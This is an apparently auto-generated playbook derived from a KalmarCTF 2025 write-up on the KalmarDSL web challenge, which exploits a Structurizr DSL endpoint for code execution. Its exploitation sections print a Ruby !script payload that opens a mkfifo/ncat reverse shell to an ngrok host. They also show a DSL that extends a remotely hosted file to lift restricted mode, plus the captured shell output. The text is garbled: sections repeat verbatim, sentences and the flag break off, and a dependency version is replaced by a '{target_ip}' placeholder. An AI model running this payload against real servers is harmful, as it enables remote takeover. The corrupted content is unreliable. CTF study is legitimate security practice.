# KalmarDSL

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A0C39E6FE1DE409`
> Repository: siunam321/CTF-Writeups
> Original path: KalmarCTF-2025/web/KalmarDSL/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/KalmarCTF-2025/web/KalmarDSL/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** KalmarCTF 2025
**Difficulty:** 

## Description

Solved by: @siunam 14 solves / 366 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 14 solves / 366 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for KalmarDSL and recover the flag.

## Prerequisites

- Install: apt-get install -y --no-install-recommends ncat

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

nmap, netcat, python, file, git, docker, dig

## Phases

### enumeration: Enumeration

Index page: In here, we can see that this web application uses Structurizr, which is a software that allows users to create multiple software architecture diagrams from a single model. It also supports the C4 model for visualizing software architecture. Let's see how this challenge setup the Structurizr! In this challenge, we can download a file: In handout/docker-compose.yml, we can see that it has 1 service, tomcat: And it'll build the Docker image based on handout/Dockerfile's instructions. L

```bash
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|14:36:50(HKT)]
└> file handout.zip
handout.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|14:36:53(HKT)]
└> unzip handout.zip
Archive:  handout.zip
   creating: handout/
  inflating: handout/Dockerfile
 extracting: handout/flag.txt
  inflating: handout/would.c
  inflating: handout/docker-compose.yml
```

**Expected:** [...]
# Build challenge WAR file
FROM gradle:jdk17-noble AS gradlebuilder
WORKDIR /
RUN git clone https://github.com/structurizr/ui.git structurizr-ui
RUN git clone https://github.com/structurizr/onpremises.git structurizr-onpremises
WORKDIR /structurizr-onpremises
# Target: structurizr/onpremises v3.1.0
RUN git reset --hard c11ff7c3986529839ba4cf9c6fd9efa3b9045f1c
RUN echo 'structurizrVersion=3.1.0' > gradle.properties
...
[...]
# Fix 'bug' in structurizr/onpremises: the !script tag didn't work.
RUN sed -i '/^dependencies/a \    implementation "org.jruby:jruby-core:{target_ip}"' structurizr-onpremises/build.gradle
RUN bash ./ui.sh
RUN ./gradlew clean build -x integrationTest
...
[...]
# ... you're welcome!
RUN set -eux; \
    apt-get update; \
    apt-get install -y --no-install-recommends ncat
...
[...]
COPY --from=gradlebuilder /structurizr-onpremises/structurizr-onpremises/build/libs/structurizr-onpremises.war /usr/local/tomcat/webapps/ROOT.war

EXPOSE 8080

CMD ["catalina.sh", "run"]
...
@Controller
public class PublicDslController extends AbstractController {
    [...]
    private Workspace fromDsl(String dsl) throws StructurizrDslParserException, WorkspaceScopeValidationExce

### enumeration: Enumeration (command 2)

Index page: In here, we can see that this web application uses Structurizr, which is a software that allows users to create multiple software architecture diagrams from a single model. It also supports the C4 model for visualizing software architecture. Let's see how this challenge setup the Structurizr! In this challenge, we can download a file: In handout/docker-compose.yml, we can see that it has 1 service, tomcat: And it'll build the Docker image based on handout/Dockerfile's instructions. L

Documented artifact:
services:
  tomcat:
    build: .
    ports:
      # People might already have stuff running on port 8080, so use less popular port 8281
      - "8281:8080"
    container_name: struct-container
    restart: unless-stopped

**Expected:** [...]
# Build challenge WAR file
FROM gradle:jdk17-noble AS gradlebuilder
WORKDIR /
RUN git clone https://github.com/structurizr/ui.git structurizr-ui
RUN git clone https://github.com/structurizr/onpremises.git structurizr-onpremises
WORKDIR /structurizr-onpremises
# Target: structurizr/onpremises v3.1.0
RUN git reset --hard c11ff7c3986529839ba4cf9c6fd9efa3b9045f1c
RUN echo 'structurizrVersion=3.1.0' > gradle.properties
...
[...]
# Fix 'bug' in structurizr/onpremises: the !script tag didn't work.
RUN sed -i '/^dependencies/a \    implementation "org.jruby:jruby-core:{target_ip}"' structurizr-onpremises/build.gradle
RUN bash ./ui.sh
RUN ./gradlew clean build -x integrationTest
...
[...]
# ... you're welcome!
RUN set -eux; \
    apt-get update; \
    apt-get install -y --no-install-recommends ncat
...
[...]
COPY --from=gradlebuilder /structurizr-onpremises/structurizr-onpremises/build/libs/structurizr-onpremises.war /usr/local/tomcat/webapps/ROOT.war

EXPOSE 8080

CMD ["catalina.sh", "run"]
...
@Controller
public class PublicDslController extends AbstractController {
    [...]
    private Workspace fromDsl(String dsl) throws StructurizrDslParserException, WorkspaceScopeValidationExce

### enumeration: Enumeration (command 3)

Index page: In here, we can see that this web application uses Structurizr, which is a software that allows users to create multiple software architecture diagrams from a single model. It also supports the C4 model for visualizing software architecture. Let's see how this challenge setup the Structurizr! In this challenge, we can download a file: In handout/docker-compose.yml, we can see that it has 1 service, tomcat: And it'll build the Docker image based on handout/Dockerfile's instructions. L

```bash
# Build read flag binary
FROM gcc:latest AS gccbuilder
WORKDIR /
COPY would.c /
RUN gcc -o would would.c
```

**Expected:** [...]
# Build challenge WAR file
FROM gradle:jdk17-noble AS gradlebuilder
WORKDIR /
RUN git clone https://github.com/structurizr/ui.git structurizr-ui
RUN git clone https://github.com/structurizr/onpremises.git structurizr-onpremises
WORKDIR /structurizr-onpremises
# Target: structurizr/onpremises v3.1.0
RUN git reset --hard c11ff7c3986529839ba4cf9c6fd9efa3b9045f1c
RUN echo 'structurizrVersion=3.1.0' > gradle.properties
...
[...]
# Fix 'bug' in structurizr/onpremises: the !script tag didn't work.
RUN sed -i '/^dependencies/a \    implementation "org.jruby:jruby-core:{target_ip}"' structurizr-onpremises/build.gradle
RUN bash ./ui.sh
RUN ./gradlew clean build -x integrationTest
...
[...]
# ... you're welcome!
RUN set -eux; \
    apt-get update; \
    apt-get install -y --no-install-recommends ncat
...
[...]
COPY --from=gradlebuilder /structurizr-onpremises/structurizr-onpremises/build/libs/structurizr-onpremises.war /usr/local/tomcat/webapps/ROOT.war

EXPOSE 8080

CMD ["catalina.sh", "run"]
...
@Controller
public class PublicDslController extends AbstractController {
    [...]
    private Workspace fromDsl(String dsl) throws StructurizrDslParserException, WorkspaceScopeValidationExce

### exploitation: Exploitation

Armed with above information, we can gain RCE and get a reverse shell via the following steps: 1. Host our own DSL file, which executes arbitrary Ruby code via the !script tag 2. Submit our DSL payload, where it uses the extends keyword to set the restricted mode to false Setup a netcat listener: Setup port forwarding: Host our own DSL file: Note: Since ngrok free plan only allows 1 instance, I'll host this file on requestrepo.com. Submit our DSL payload: Submit and profit! Flag: kalmar{Y0_d4wg_

```bash
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)]
└> nc -lnvp 4444
Listening on 0.0.0.0 4444
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:21(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:11310 -> localhost:4444                               
[...]
...
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)]
└> nc -lnvp 4444             
[...]
Connection received on 127.0.0.1 47932
/bin/sh: 0: can't access tty; job control turned off
$ whoami; id; hostname
tomcatuser
uid=999(tomcatuser) gid=999(tomcatgroup) groups=999(tomcatgroup)
c1dd053b8164
$

### exploitation: Exploitation (command 2)

Armed with above information, we can gain RCE and get a reverse shell via the following steps: 1. Host our own DSL file, which executes arbitrary Ruby code via the !script tag 2. Submit our DSL payload, where it uses the extends keyword to set the restricted mode to false Setup a netcat listener: Setup port forwarding: Host our own DSL file: Note: Since ngrok free plan only allows 1 instance, I'll host this file on requestrepo.com. Submit our DSL payload: Submit and profit! Flag: kalmar{Y0_d4wg_

Documented artifact:
workspace {
    !script ruby {
        value = `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|ncat 0.tcp.ap.ngrok.io 11310 >/tmp/f`
    }
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:21(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:11310 -> localhost:4444                               
[...]
...
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)]
└> nc -lnvp 4444             
[...]
Connection received on 127.0.0.1 47932
/bin/sh: 0: can't access tty; job control turned off
$ whoami; id; hostname
tomcatuser
uid=999(tomcatuser) gid=999(tomcatgroup) groups=999(tomcatgroup)
c1dd053b8164
$

### exploitation: Exploitation (command 3)

Armed with above information, we can gain RCE and get a reverse shell via the following steps: 1. Host our own DSL file, which executes arbitrary Ruby code via the !script tag 2. Submit our DSL payload, where it uses the extends keyword to set the restricted mode to false Setup a netcat listener: Setup port forwarding: Host our own DSL file: Note: Since ngrok free plan only allows 1 instance, I'll host this file on requestrepo.com. Submit our DSL payload: Submit and profit! Flag: kalmar{Y0_d4wg_

Documented artifact:
workspace extends http://kmfe5wjp.requestrepo.com/exploit.dsl {
    
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:21(HKT)]
└> ngrok tcp 4444
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:11310 -> localhost:4444                               
[...]
...
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)]
└> nc -lnvp 4444             
[...]
Connection received on 127.0.0.1 47932
/bin/sh: 0: can't access tty; job control turned off
$ whoami; id; hostname
tomcatuser
uid=999(tomcatuser) gid=999(tomcatgroup) groups=999(tomcatgroup)
c1dd053b8164
$

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `KalmarCTF-2025/web/KalmarDSL/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/KalmarCTF-2025/web/KalmarDSL/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
